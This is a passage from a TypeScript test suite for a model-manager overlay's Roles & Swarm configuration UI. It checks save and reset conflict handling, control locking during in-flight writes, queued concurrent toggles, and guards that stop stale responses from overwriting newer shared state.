    // Retry save after external issue clears: Alpha was already committed so only Beta runs, then saveOrchestratorRolesConfig(cfg, revA)
    roleBReject = false;
    callOrder.length = 0;
    await f.click('Save', modal);
    expect(callOrder).toEqual(['role:models/b:[]->["executor"]', `config:${revA}`]);

    // Reset defaults conflict with status: 409 AND resolved { success: false } without .status both surface clearly
    await f.click('Reset defaults', modal);
    await f.click('Reset defaults', f.document.querySelector('.agy-modal-stacked')!);
    expect(modal.querySelector('.agy-modal-status')?.textContent).toContain(
      'Roles & Swarm configuration changed. Reload and try again.',
    );

    f.handlers['storage:reset-orchestrator-roles-config'] = () => ({
      success: false,
      error: 'Reset blocked by loopback conflict.',
    });
    await f.click('Reset defaults', modal);
    await f.click('Reset defaults', f.document.querySelector('.agy-modal-stacked')!);
    expect(modal.querySelector('.agy-modal-status')?.textContent).toContain('Reset blocked by loopback conflict.');

    // Save config conflict with status: 409 surfaces error without mutating local revision
    f.handlers['storage:save-orchestrator-roles-config'] = () => {
      throw Object.assign(new Error('Roles & Swarm configuration changed. Reload and try again.'), { status: 409 });
    };
    await f.click('Save', modal);
    expect(modal.querySelector('.agy-modal-status')?.textContent).toContain(
      'Roles & Swarm configuration changed. Reload and try again.',
    );

    // Closing modal mid-flight blocks subsequent unstarted writes while refreshing for the completed one
    let releaseFirst!: (value: { success: boolean }) => void;
    let secondStarted = false;
    const closeRoleCalls: string[] = [];
    f.handlers['storage:save-custom-model'] = (payload) => {
      const req = payload as { action?: string; name?: string };
      if (req.name) closeRoleCalls.push(req.name);
      if (req.name === 'models/a') {
        return new Promise((resolve) => {
          releaseFirst = resolve;
        });
      }
      secondStarted = true;
      return { success: true };
    };
    const alphaOrch2 = modal.querySelector<HTMLButtonElement>(
      '[data-model-name="models/a"] button[data-role-action="orchestrator"]',
    )!;
    const betaExec2 = modal.querySelector<HTMLButtonElement>(
      '[data-model-name="models/b"] button[data-role-action="executor"]',
    )!;
    alphaOrch2.click();
    betaExec2.click();
    await settle();

    const saveBtn = Array.from(modal.querySelectorAll<HTMLButtonElement>('button')).find(
      (b) => b.textContent === 'Save',
    )!;
    const resetBtn = Array.from(modal.querySelectorAll<HTMLButtonElement>('button')).find(
      (b) => b.textContent === 'Reset defaults',
    )!;
    saveBtn.click();
    await settle();
    // Both Save and Reset defaults are locked during mutation
    expect(saveBtn.disabled).toBe(true);
    expect(resetBtn.disabled).toBe(true);
    const refreshesBeforeClose = refreshCount;
    await f.click('Close', modal);
    expect(f.document.getElementById('agy-modal-card')).toBeNull();
    releaseFirst({ success: true });
    await settle();
    await settle();
    expect(secondStarted).toBe(false);
    expect(refreshCount).toBeGreaterThan(refreshesBeforeClose);
    expect(closeRoleCalls).toEqual(['models/a']);
    expect(roleCallCount).toBe(3);
  });

  it('blocks Save on corrupt-fallback while allowing matching Reset defaults, and switches Preview between server and local draft', async () => {
    const models = makeSavedModels(1);
    const f = await fixture(undefined, models);
    let source: 'corrupt-fallback' | 'default' = 'corrupt-fallback';
    let saveCalled = false;
    let resetRevision: unknown;
    f.handlers['storage:get-orchestrator-roles-config'] = () => ({
      config: { ...baseDefaults },
      defaults: baseDefaults,
      effectiveRoles: { orchestrators: ['gemini-4-neon'], executors: [] },
      effectiveSwarm: {
        mode: 'off',
        defaultWorkerStatus: 'inherit',
        suggestedModels: [],
        suggestedCatalogIds: [],
        unavailableModels: [],
      },
      configSource: source,
      revision: revA,
    });
    f.handlers['storage:save-orchestrator-roles-config'] = () => {
      saveCalled = true;
      return {
        success: true,
        config: { ...baseDefaults },
        defaults: baseDefaults,
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: revB,
      };
    };
    f.handlers['storage:reset-orchestrator-roles-config'] = (expectedRevision) => {
      resetRevision = expectedRevision;
      source = 'default';
      return {
        success: true,
        config: { ...baseDefaults },
        defaults: baseDefaults,
        effectiveRoles: { orchestrators: ['gemini-4-neon'], executors: [] },
        effectiveSwarm: {
          mode: 'off',
          defaultWorkerStatus: 'inherit',
          suggestedModels: [],
          suggestedCatalogIds: [],
          unavailableModels: [],
        },
        configSource: 'default',
        revision: revB,
      };
    };

    await f.click('Roles & Swarm');
    const modal = f.document.getElementById('agy-modal-card')!;
    const preview = f.document.getElementById('agy-orch-preview')!;
    expect(preview.textContent).toContain('"previewOrigin": "server"');
    expect(preview.textContent).toContain(revA);

    // Dirty draft edit updates Preview to local-draft and clarifies pre-upstream catalog filtering
    await f.click('All enabled', f.document.getElementById('agy-orch-swarm-mode')!);
    expect(preview.textContent).toContain('"previewOrigin": "local-draft"');
    expect(preview.textContent).toContain('models/m-0');
    expect(f.document.getElementById('agy-tabpanel-orch-preview-tab')?.textContent).toMatch(/pre-upstream/i);

    // Save is blocked on corrupt-fallback without mutating disk
    await f.click('Save', modal);
    expect(saveCalled).toBe(false);
    expect(modal.querySelector('.agy-modal-status')?.textContent).toMatch(/Reset configuration before saving/i);

    // Matching confirmed Reset recovers cleanly
    await f.click('Reset defaults', modal);
    await f.click('Reset defaults', f.document.querySelector('.agy-modal-stacked')!);
    expect(resetRevision).toBe(revA);
    expect(preview.textContent).toContain('"previewOrigin": "server"');
    expect(preview.textContent).toContain(revB);
  });

  it('fails closed when getCustomModels rejects or returns an error payload without mounting a stale empty form', async () => {
    for (const badResponse of [
      () => Promise.reject(new Error('Models file locked')),
      () => ({ success: false, error: 'Custom models load failed' }),
    ]) {
      const f = await fixture();
      f.handlers['storage:get-orchestrator-roles-config'] = () => ({
        config: { ...baseDefaults, includeCustomInSwarmSuggestedModels: true },
        defaults: baseDefaults,
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: revA,
      });
      f.handlers['storage:get-custom-models'] = badResponse;
      await f.click('Roles & Swarm');
      const modal = f.document.getElementById('agy-modal-card')!;
      expect(modal.querySelector('.agy-modal-status')?.textContent).toMatch(
        /Models file locked|Custom models load failed/,
      );
      expect(f.document.getElementById('agy-orch-swarm-mode')).toBeNull();
      expect(Array.from(modal.querySelectorAll('button')).some((b) => b.textContent === 'Save')).toBe(false);
    }
  });

  it('freezes all draft-editing controls during Save/Reset so in-flight clicks cannot be silently dropped', async () => {
    const models = makeSavedModels(2);
    const f = await fixture(undefined, models);
    let releaseSave!: (value: Record<string, unknown>) => void;
    let savedConfig: Record<string, unknown> | undefined;
    f.handlers['storage:get-orchestrator-roles-config'] = () => ({
      config: { ...baseDefaults },
      defaults: baseDefaults,
      effectiveRoles: { orchestrators: [], executors: [] },
      configSource: 'file',
      revision: revA,
    });
    f.handlers['storage:save-orchestrator-roles-config'] = (cfg) => {
      savedConfig = cfg as Record<string, unknown>;
      return new Promise((resolve) => {
        releaseSave = resolve;
      });
    };

    await f.click('Roles & Swarm');
    const modal = f.document.getElementById('agy-modal-card')!;
    const search = f.document.getElementById('agy-roles-model-search') as HTMLInputElement;
    const allRadio = modal.querySelector<HTMLButtonElement>('#agy-orch-swarm-mode [data-swarm-mode="all"]')!;
    const orchBtn = modal.querySelector<HTMLButtonElement>(
      '[data-model-name="models/m-0"] button[data-role-action="orchestrator"]',
    )!;
    const swarmBtn = modal.querySelector<HTMLButtonElement>(
      '[data-model-name="models/m-0"] button[data-role-action="swarm"]',
    )!;
    const modeSelect = f.document.getElementById('agy-orch-mode') as HTMLSelectElement;
    const pinnedOrch = f.document.getElementById('agy-orch-pinned-orch') as HTMLTextAreaElement;
    const quickAllBtn = Array.from(modal.querySelectorAll<HTMLButtonElement>('button')).find(
      (b) => b.textContent === 'All enabled',
    )!;

    await f.click('Save', modal);
    expect(search.disabled).toBe(true);
    expect(allRadio.disabled).toBe(true);
    expect(orchBtn.disabled).toBe(true);
    expect(swarmBtn.disabled).toBe(true);
    expect(modeSelect.disabled).toBe(true);
    expect(pinnedOrch.disabled).toBe(true);
    expect(quickAllBtn.disabled).toBe(true);

    // Even direct programmatic clicks while mutating are ignored
    allRadio.click();
    orchBtn.click();
    await settle();

    releaseSave({
      success: true,
      config: savedConfig,
      defaults: baseDefaults,
      effectiveRoles: { orchestrators: [], executors: [] },
      configSource: 'file',
      revision: revB,
    });
    await settle();
    expect(search.disabled).toBe(false);
    expect(allRadio.disabled).toBe(false);
    expect(allRadio.getAttribute('aria-checked')).toBe('false');
    expect(orchBtn.getAttribute('aria-pressed')).toBe('false');
  });

  it('prevents a closed modal instance slow Save from overwriting state.orchestratorRolesConfig set by a newer modal instance', async () => {
    const dom = new JSDOM('<!doctype html><html><body></body></html>', { url: 'http://127.0.0.1/' });
    openWindows.push(dom);
    const prevDocument = globalThis.document;
    const prevWindow = globalThis.window;
    const prevHTMLElement = globalThis.HTMLElement;
    globalThis.document = dom.window.document;
    globalThis.window = dom.window as unknown as Window & typeof globalThis;
    globalThis.HTMLElement = dom.window.HTMLElement;
    try {
      const { openRolesSwarmModal } = await import('../src/overlay/roles-swarm-modal');
      const state = overlayTypes.createPreloadState();
      let releaseSlowSave!: (value: overlayTypes.ActionResult & overlayTypes.OrchestratorRolesPayload) => void;
      const getSpy = vi.spyOn(overlayTypes.storageAPI, 'getOrchestratorRolesConfig').mockResolvedValue({
        config: { ...baseDefaults, mode: 'merge' },
        defaults: { ...baseDefaults },
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: revA,
      });
      const modelsSpy = vi.spyOn(overlayTypes.storageAPI, 'getCustomModels').mockResolvedValue([]);
      const saveSpy = vi.spyOn(overlayTypes.storageAPI, 'saveOrchestratorRolesConfig').mockImplementation(
        () =>
          new Promise((resolve) => {
            releaseSlowSave = resolve;
          }),
      );
      const resetSpy = vi.spyOn(overlayTypes.storageAPI, 'resetOrchestratorRolesConfig').mockResolvedValue({
        success: true,
        config: { ...baseDefaults, mode: 'merge' },
        defaults: { ...baseDefaults },
        effectiveRoles: { orchestrators: ['gemini-4-neon'], executors: [] },
        configSource: 'default',
        revision: revB,
      });
      const modelsChanged = vi.fn(async () => {});
      const notifySpy = vi.fn();
      state.onNotifyConfigChange = notifySpy;

      try {
        // Instance 1 opens, initiates slow Save (replace mode), then closes before resolution
        await openRolesSwarmModal({ state, modelsChanged });
        const modal1 = dom.window.document.getElementById('agy-modal-card')!;
        (dom.window.document.getElementById('agy-orch-mode') as HTMLSelectElement).value = 'replace';
        Array.from(modal1.querySelectorAll<HTMLButtonElement>('button'))
          .find((b) => b.textContent === 'Save')!
          .click();
        await settle();
        Array.from(modal1.querySelectorAll<HTMLButtonElement>('button'))
          .find((b) => b.textContent === 'Close')!
          .click();
        await settle();

        // Instance 2 opens and completes Reset defaults cleanly
        await openRolesSwarmModal({ state, modelsChanged });
        const modal2 = dom.window.document.getElementById('agy-modal-card')!;
        Array.from(modal2.querySelectorAll<HTMLButtonElement>('button'))
          .find((b) => b.textContent === 'Reset defaults')!
          .click();
        await settle();
        Array.from(
          dom.window.document.querySelector('.agy-modal-stacked')!.querySelectorAll<HTMLButtonElement>('button'),
        )
          .find((b) => b.textContent === 'Reset defaults')!
          .click();
        await settle();
        expect(state.orchestratorRolesConfig?.revision).toBe(revB);
        expect(state.orchestratorRolesConfig?.config.mode).toBe('merge');

        // Instance 1's slow Save finally resolves -> still refreshes/notifies, but does NOT clobber state.orchestratorRolesConfig
        const notifyBefore = notifySpy.mock.calls.length;
        const refreshBefore = modelsChanged.mock.calls.length;
        releaseSlowSave({
          success: true,
          config: { ...baseDefaults, mode: 'replace' },
          defaults: { ...baseDefaults },
          effectiveRoles: { orchestrators: [], executors: [] },
          configSource: 'file',
          revision: 'c'.repeat(64),
        });
        await settle();
        expect(notifySpy.mock.calls.length).toBe(notifyBefore + 1);
        expect(modelsChanged.mock.calls.length).toBe(refreshBefore + 1);
        expect(state.orchestratorRolesConfig?.revision).toBe(revB);
        expect(state.orchestratorRolesConfig?.config.mode).toBe('merge');
      } finally {
        getSpy.mockRestore();
        modelsSpy.mockRestore();
        saveSpy.mockRestore();
        resetSpy.mockRestore();
      }
    } finally {
      globalThis.document = prevDocument;
      globalThis.window = prevWindow;
      globalThis.HTMLElement = prevHTMLElement;
    }
  });
});

describe('row-level Swarm controls, queued concurrency, and scoped CSS', () => {
  const revA = 'a'.repeat(64);
  const revB = 'b'.repeat(64);
  const revC = 'c'.repeat(64);
  const baseDefaults = {
    schemaVersion: 1,
    fallbackSynthesis: 'auto',
    mode: 'merge',
    customPlacement: 'append',
    filterByUpstreamCatalog: true,
    roleIdMode: 'exact',
  } as const;

  it('renders Swarm pill and queues concurrent Swarm row clicks sequentially with fresh model/config re-fetches', async () => {
    const initialModels = [
      { ...model, name: 'models/alpha', displayName: 'Alpha', externalModelName: 'alpha' },
      { ...model, name: 'models/beta', displayName: 'Beta', externalModelName: 'beta' },
    ];
    let currentModels = structuredClone(initialModels);
    let currentConfig: Record<string, unknown> = {
      ...baseDefaults,
      includeCustomInSwarmSuggestedModels: true,
      swarmSuggestedModels: ['models/alpha'],
    };
    let currentRevision = revA;
    let releaseFirstSave!: (value: Record<string, unknown>) => void;
    let saveCount = 0;

    const f = await fixture(undefined, initialModels, undefined, ({ setHandler }) => {
      setHandler('storage:get-custom-models', () => structuredClone(currentModels));
      setHandler('storage:get-orchestrator-roles-config', () => ({
        config: currentConfig,
        defaults: baseDefaults,
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: currentRevision,
      }));
      setHandler('storage:save-orchestrator-roles-config', (nextCfg, expectedRevision) => {
        saveCount++;
        const nextRev = saveCount === 1 ? revB : revC;
        if (saveCount === 1) {
          expect(expectedRevision).toBe(revA);
          // Add another model before the queued 2nd click executes to prove fresh re-fetch
          currentModels.push({ ...model, name: 'models/gamma', displayName: 'Gamma', externalModelName: 'gamma' });
          currentConfig = nextCfg as Record<string, unknown>;
          currentRevision = nextRev;
          return new Promise((resolve) => {
            releaseFirstSave = resolve;
          });
        }
        expect(expectedRevision).toBe(revB);
        currentConfig = nextCfg as Record<string, unknown>;
        currentRevision = nextRev;
        return {
          success: true,
          config: currentConfig,
          defaults: baseDefaults,
          effectiveRoles: { orchestrators: [], executors: [] },
          configSource: 'file',
          revision: currentRevision,
        };
      });
    });

    const alphaRow = () =>
      f.document.querySelector<HTMLElement>('#agy-custom-models-content [data-model-name="models/alpha"]')!;
    const betaRow = () =>
      f.document.querySelector<HTMLElement>('#agy-custom-models-content [data-model-name="models/beta"]')!;
    expect(alphaRow().querySelector('.agy-pill-swarm')?.textContent).toBe('Swarm');
    expect(betaRow().querySelector('.agy-pill-swarm')).toBeNull();

    const alphaSwarm = Array.from(alphaRow().querySelectorAll<HTMLButtonElement>('button')).find(
      (b) => b.textContent === 'Swarm',
    )!;
    const betaSwarm = Array.from(betaRow().querySelectorAll<HTMLButtonElement>('button')).find(
      (b) => b.textContent === 'Swarm',
    )!;
    expect(alphaSwarm.getAttribute('aria-pressed')).toBe('true');
    expect(betaSwarm.getAttribute('aria-pressed')).toBe('false');

    // Click Alpha off and Beta on concurrently: 2nd click queues behind 1st and reads updated revB state
    alphaSwarm.click();
    betaSwarm.click();
    await settle();
    expect(saveCount).toBe(1);

    releaseFirstSave({
      success: true,
      config: currentConfig,
      defaults: baseDefaults,
      effectiveRoles: { orchestrators: [], executors: [] },
      configSource: 'file',
      revision: revB,
    });
    await settle();
    await settle();
    expect(saveCount).toBe(2);
    expect(currentConfig.swarmSuggestedModels).toEqual(['models/beta']);
    expect(betaRow().querySelector('.agy-pill-swarm')?.textContent).toBe('Swarm');
    expect(alphaRow().querySelector('.agy-pill-swarm')).toBeNull();
  });

  it('fails closed on corrupt-fallback, missing revision, and loopback rejections, recovers queue tail, and falls back status targets', async () => {
    const models = [{ ...model, name: 'models/alpha', displayName: 'Alpha' }];
    let rolesHandler: () => Record<string, unknown> = () => ({
      config: { ...baseDefaults },
      defaults: baseDefaults,
      effectiveRoles: { orchestrators: [], executors: [] },
      configSource: 'corrupt-fallback',
      revision: revA,
    });
    let saveCalled = 0;
    let saveImpl: (cfg: unknown, rev?: unknown) => Record<string, unknown> = () => {
      saveCalled++;
      return {
        success: true,
        config: { ...baseDefaults, includeCustomInSwarmSuggestedModels: true, swarmSuggestedModels: ['models/alpha'] },
        defaults: baseDefaults,
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: revB,
      };
    };

    const f = await fixture(undefined, models, undefined, ({ setHandler }) => {
      setHandler('storage:get-orchestrator-roles-config', () => rolesHandler());
      setHandler('storage:save-orchestrator-roles-config', (cfg, rev) => saveImpl(cfg, rev));
    });

    const alphaRow = () =>
      f.document.querySelector<HTMLElement>('#agy-custom-models-content [data-model-name="models/alpha"]')!;
    const swarmBtn = () =>
      Array.from(alphaRow().querySelectorAll<HTMLButtonElement>('button')).find((b) => b.textContent === 'Swarm')!;

    // 1. corrupt-fallback blocks write without calling save
    swarmBtn().click();
    await settle();
    expect(saveCalled).toBe(0);
    expect(alphaRow().querySelector('.agy-status')?.textContent).toMatch(/invalid|reset/i);

    // 2. Legacy un-enriched payload lacking revision fails closed without calling save
    rolesHandler = () => ({
      config: { ...baseDefaults },
      defaults: baseDefaults,
      effectiveRoles: { orchestrators: [], executors: [] },
      configSource: 'file',
    });
    swarmBtn().click();
    await settle();
    expect(saveCalled).toBe(0);
    expect(alphaRow().querySelector('.agy-status')?.textContent).toMatch(/revision/i);

    // 3. Resolved { success: false, error } without .status fails cleanly AND queue tail recovers for subsequent click
    let savedCfg: Record<string, unknown> = { ...baseDefaults };
    let savedRev = revA;
    rolesHandler = () => ({
      config: savedCfg,
      defaults: baseDefaults,
      effectiveRoles: { orchestrators: [], executors: [] },
      configSource: 'file',
      revision: savedRev,
    });
    saveImpl = () => {
      saveCalled++;
      return { success: false, error: 'Loopback rejected Swarm change' };
    };
    swarmBtn().click();
    await settle();
    expect(saveCalled).toBe(1);
    expect(alphaRow().querySelector('.agy-status')?.textContent).toContain('Loopback rejected Swarm change');

    saveImpl = (nextCfg) => {
      saveCalled++;
      savedCfg = nextCfg as Record<string, unknown>;
      savedRev = revB;
      return {
        success: true,
        config: savedCfg,
        defaults: baseDefaults,
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: savedRev,
      };
    };
    swarmBtn().click();
    await settle();
    expect(saveCalled).toBe(2);
    expect(alphaRow().querySelector('.agy-pill-swarm')?.textContent).toBe('Swarm');

    // 4. Detached rowStatus falls back to setRowStatusAfterRender and then #agy-main-status when row is gone
    let releaseSlow!: (value: Record<string, unknown>) => void;
    saveImpl = () =>
      new Promise((resolve) => {
        releaseSlow = resolve;
      });
    swarmBtn().click();
    await settle();
    // Re-render list via search input while row toggle is pending -> old rowStatus detached, new row exists -> setRowStatusAfterRender catches error
    const mainSearch = f.document.getElementById('agy-model-search') as HTMLInputElement;
    mainSearch.value = 'alpha';
    mainSearch.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    await settle();
    releaseSlow({ success: false, error: 'Re-rendered row error' });
    await settle();
    expect(alphaRow().querySelector('.agy-status')?.textContent).toContain('Re-rendered row error');

    // Now delete the row while toggle is in flight -> falls back to #agy-main-status
    swarmBtn().click();
    await settle();
    mainSearch.value = 'nonexistent-filter-xyz';
    mainSearch.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    await settle();
    releaseSlow({ success: false, error: 'Detached row fallback error' });
    await settle();
    expect(f.document.getElementById('agy-main-status')?.textContent).toContain('Detached row fallback error');
  });

  it('scopes new Swarm/Role/Chip/Preview CSS so zero new selectors match .agy-dialog', async () => {
    const f = await fixture();
    const style = f.document.getElementById('agy-manager-style')?.textContent || '';
    expect(style).toContain('.agy-pill-swarm');
    expect(style).toContain('.agy-role-');
    expect(style).toContain('.agy-chip');
    expect(style).toContain('.agy-swarm-');
    expect(style).toContain('.agy-preview-');

    const dialog = f.document.createElement('div');
    dialog.className = 'agy-dialog';
    dialog.setAttribute('role', 'dialog');
    f.document.body.append(dialog);
    const selectors = Array.from(style.matchAll(/([^{}@]+)\{[^{}]*\}/g))
      .map((match) => match[1].trim())
      .flatMap((group) => group.split(',').map((s) => s.trim()))
      .filter((selector) => /\.(agy-pill-swarm|agy-role-|agy-chip|agy-swarm-|agy-preview-)/.test(selector));
    expect(selectors.length).toBeGreaterThan(0);
    for (const selector of selectors) {
      expect(dialog.matches(selector), `Selector ${selector} must not match .agy-dialog`).toBe(false);
    }
  });

  it('preserves alias and disabled swarmDefaultWorkerModel selectors across unrelated modal saves', async () => {
    for (const savedDefault of ['a-alias', 'models/disabled-one']) {
      const f = await fixture(undefined, [
        { ...model, name: 'models/disabled-one', displayName: 'Disabled', enabled: false },
        { ...model, name: 'models/alpha', displayName: 'Alpha' },
      ]);
      const savedPayloads: Record<string, unknown>[] = [];
      let cfg: Record<string, unknown> = { ...baseDefaults, swarmDefaultWorkerModel: savedDefault };
      f.handlers['storage:get-orchestrator-roles-config'] = () => ({
        config: cfg,
        defaults: baseDefaults,
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: revA,
      });
      f.handlers['storage:save-orchestrator-roles-config'] = (next) => {
        savedPayloads.push(next as Record<string, unknown>);
        cfg = next as Record<string, unknown>;
        return {
          success: true,
          config: cfg,
          defaults: baseDefaults,
          effectiveRoles: { orchestrators: [], executors: [] },
          configSource: 'file',
          revision: revB,
        };
      };

      await f.click('Roles & Swarm');
      const modal = f.document.getElementById('agy-modal-card')!;
      const defaultSelect = f.document.getElementById('agy-orch-swarm-default-model') as HTMLSelectElement;
      expect(defaultSelect.value).toBe(savedDefault);
      f.input('agy-orch-mode', 'replace');
      await f.click('Save', modal);
      expect(savedPayloads).toHaveLength(1);
      expect(savedPayloads[0].swarmDefaultWorkerModel).toBe(savedDefault);
      expect(savedPayloads[0].mode).toBe('replace');
    }
  });

  it('prevents an in-flight modal load or slow list GET from reverting state.orchestratorRolesConfig after a row Swarm commit', async () => {
    const dom = new JSDOM('<!doctype html><html><body></body></html>', { url: 'http://127.0.0.1/' });
    openWindows.push(dom);
    const prevDocument = globalThis.document;
    const prevWindow = globalThis.window;
    const prevHTMLElement = globalThis.HTMLElement;
    globalThis.document = dom.window.document;
    globalThis.window = dom.window as unknown as Window & typeof globalThis;
    globalThis.HTMLElement = dom.window.HTMLElement;
    try {
      const rolesModule = await import('../src/overlay/roles-swarm-modal');
      const state = overlayTypes.createPreloadState();
      let releaseModalModels!: (value: overlayTypes.CustomModelEntry[]) => void;
      const getSpy = vi.spyOn(overlayTypes.storageAPI, 'getOrchestratorRolesConfig').mockResolvedValue({
        config: { ...baseDefaults },
        defaults: { ...baseDefaults },
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: revA,
      });
      const modelsSpy = vi.spyOn(overlayTypes.storageAPI, 'getCustomModels').mockImplementation(
        () =>
          new Promise((resolve) => {
            releaseModalModels = resolve;
          }),
      );
      try {
        // Modal opens and receives revA, then awaits getCustomModels()
        const modalPromise = rolesModule.openRolesSwarmModal({ state, modelsChanged: vi.fn(async () => {}) });
        await settle();

        // Meanwhile a row Swarm toggle commits revB to shared state
        const r2Payload: overlayTypes.OrchestratorRolesPayload = {
          config: {
            ...baseDefaults,
            includeCustomInSwarmSuggestedModels: true,
            swarmSuggestedModels: ['models/alpha'],
          },
          defaults: { ...baseDefaults },
          effectiveRoles: { orchestrators: [], executors: [] },
          configSource: 'file',
          revision: revB,
        };
        const r2Gen = rolesModule.beginRolesConfigGeneration(state);
        rolesModule.publishRolesConfigIfCurrent(state, r2Gen, r2Payload);
        expect(state.orchestratorRolesConfig?.revision).toBe(revB);

        // Delayed getCustomModels() for the modal completes -> must NOT overwrite revB back to revA
        releaseModalModels([]);
        await modalPromise;
        expect(state.orchestratorRolesConfig?.revision).toBe(revB);
        expect(state.orchestratorRolesConfig?.config.swarmSuggestedModels).toEqual(['models/alpha']);
      } finally {
        getSpy.mockRestore();
        modelsSpy.mockRestore();
      }
    } finally {
      globalThis.document = prevDocument;
      globalThis.window = prevWindow;
      globalThis.HTMLElement = prevHTMLElement;
    }

    // End-to-end fixture interleaving: slow background list GET reading R1 completes after row Swarm commit R2
    const models = [{ ...model, name: 'models/alpha', displayName: 'Alpha' }];
    let cfg: Record<string, unknown> = { ...baseDefaults };
    let rev = revA;
    let releaseStaleListModels: ((value: unknown[]) => void) | undefined;
    let holdNextListGet = false;
    const f = await fixture(undefined, models, undefined, ({ setHandler }) => {
      setHandler('storage:get-orchestrator-roles-config', () => ({
        config: cfg,
        defaults: baseDefaults,
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: rev,
      }));
      setHandler('storage:get-custom-models', () => {
        if (holdNextListGet) {
          holdNextListGet = false;
          return new Promise((resolve) => {
            releaseStaleListModels = resolve;
          });
        }
        return structuredClone(models);
      });
      setHandler('storage:save-orchestrator-roles-config', (nextCfg) => {
        cfg = nextCfg as Record<string, unknown>;
        rev = revB;
        return {
          success: true,
          config: cfg,
          defaults: baseDefaults,
          effectiveRoles: { orchestrators: [], executors: [] },
          configSource: 'file',
          revision: revB,
        };
      });
    });

    const alphaRow = () =>
      f.document.querySelector<HTMLElement>('#agy-custom-models-content [data-model-name="models/alpha"]')!;
    // Start a slow list refresh reading revA (off)
    holdNextListGet = true;
    const searchInput = f.document.getElementById('agy-model-search') as HTMLInputElement;
    searchInput.value = 'alpha';
    searchInput.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    await settle();

    // Commit revB via row Swarm toggle before the older list refresh finishes
    Array.from(alphaRow().querySelectorAll<HTMLButtonElement>('button'))
      .find((b) => b.textContent === 'Swarm')!
      .click();
    await settle();
    expect(alphaRow().querySelector('.agy-pill-swarm')?.textContent).toBe('Swarm');

    // Release the older stalled list fetch -> must NOT overwrite the Swarm pill back to off
    releaseStaleListModels?.(structuredClone(models));
    await settle();
    expect(alphaRow().querySelector('.agy-pill-swarm')?.textContent).toBe('Swarm');
  });

  it('prevents an earlier row Swarm commit whose response arrives late from regressing state after a newer modal Save', async () => {
    const dom = new JSDOM(
      '<!doctype html><html><body><div id="agy-custom-models-section"><div id="agy-main-status"></div><div id="agy-custom-models-content"></div></div></body></html>',
      { url: 'http://127.0.0.1/' },
    );
    openWindows.push(dom);
    const prevDocument = globalThis.document;
    const prevWindow = globalThis.window;
    const prevHTMLElement = globalThis.HTMLElement;
    const prevElement = globalThis.Element;
    globalThis.document = dom.window.document;
    globalThis.window = dom.window as unknown as Window & typeof globalThis;
    globalThis.HTMLElement = dom.window.HTMLElement;
    globalThis.Element = dom.window.Element;
    try {
      const { createModelManagerPanel } = await import('../src/overlay/model-manager-panel');
      const state = overlayTypes.createPreloadState();
      const observedNotifyStates: Array<string | undefined> = [];
      state.onNotifyConfigChange = () => {
        observedNotifyStates.push(state.orchestratorRolesConfig?.revision);
      };
      const models: overlayTypes.CustomModelEntry[] = [{ ...model, name: 'models/alpha', displayName: 'Alpha' }];
      let latestServerPayload: overlayTypes.OrchestratorRolesPayload = {
        config: { ...baseDefaults },
        defaults: { ...baseDefaults },
        effectiveRoles: { orchestrators: [], executors: [] },
        configSource: 'file',
        revision: revA,
      };
      let releaseRowSave!: (value: overlayTypes.ActionResult & overlayTypes.OrchestratorRolesPayload) => void;
      let saveCall = 0;

      const getSpy = vi
        .spyOn(overlayTypes.storageAPI, 'getOrchestratorRolesConfig')
        .mockImplementation(async () => latestServerPayload);
      const modelsSpy = vi.spyOn(overlayTypes.storageAPI, 'getCustomModels').mockResolvedValue(models);
      const saveSpy = vi.spyOn(overlayTypes.storageAPI, 'saveOrchestratorRolesConfig').mockImplementation((nextCfg) => {
        saveCall++;
        const nextPayload: overlayTypes.ActionResult & overlayTypes.OrchestratorRolesPayload = {
          success: true,
          config: nextCfg,
          defaults: { ...baseDefaults },
          effectiveRoles: { orchestrators: [], executors: [] },
          configSource: 'file',
          revision: saveCall === 1 ? revB : revC,
        };
        latestServerPayload = nextPayload;
        if (saveCall === 1) {
          return new Promise((resolve) => {
            releaseRowSave = resolve;
          });
        }
        return Promise.resolve(nextPayload);
      });

      try {
        const googleFleet: overlayTypes.GoogleFleetPanel = {
          invalidateQuotas: () => {},
          refreshFleetQuotas: async () => {},
          renderGoogleFleet: () => {},
        };
        const panel = createModelManagerPanel(state, googleFleet);
        await panel.renderCustomModelsList();

        // 1. Row Swarm save (R1 -> revB) starts first, commits on server, but its response stalls
        const swarmBtn = Array.from(dom.window.document.querySelectorAll<HTMLButtonElement>('button')).find(
          (b) => b.textContent === 'Swarm',
        )!;
        swarmBtn.click();
        await settle();
        expect(saveCall).toBe(1);

        // 2. Modal opens and saves R2 -> revC before R1 response arrives
        await panel.openOrchestratorRoles();
        const modal = dom.window.document.getElementById('agy-modal-card')!;
        (dom.window.document.getElementById('agy-orch-mode') as HTMLSelectElement).value = 'replace';
        Array.from(modal.querySelectorAll<HTMLButtonElement>('button'))
          .find((b) => b.textContent === 'Save')!
          .click();
        await settle();
        expect(saveCall).toBe(2);
        expect(state.orchestratorRolesConfig?.revision).toBe(revC);

        // Fail the trailing background list refresh so we directly observe whether late R1 regressed shared state
        modelsSpy.mockRejectedValueOnce(new Error('transient models refresh error'));
        releaseRowSave({
          success: true,
          config: {
            ...baseDefaults,
            includeCustomInSwarmSuggestedModels: true,
            swarmSuggestedModels: ['models/alpha'],
          },
          defaults: { ...baseDefaults },
          effectiveRoles: { orchestrators: [], executors: [] },
          configSource: 'file',
          revision: revB,
        });
        await settle();

        // Must NEVER regress to R1 (revB) when late R1 response resolves or onNotifyConfigChange fires
        expect(observedNotifyStates[observedNotifyStates.length - 1]).toBe(revC);
        expect(state.orchestratorRolesConfig?.revision).toBe(revC);
      } finally {
        getSpy.mockRestore();
        modelsSpy.mockRestore();
        saveSpy.mockRestore();
      }
    } finally {
      globalThis.document = prevDocument;
      globalThis.window = prevWindow;
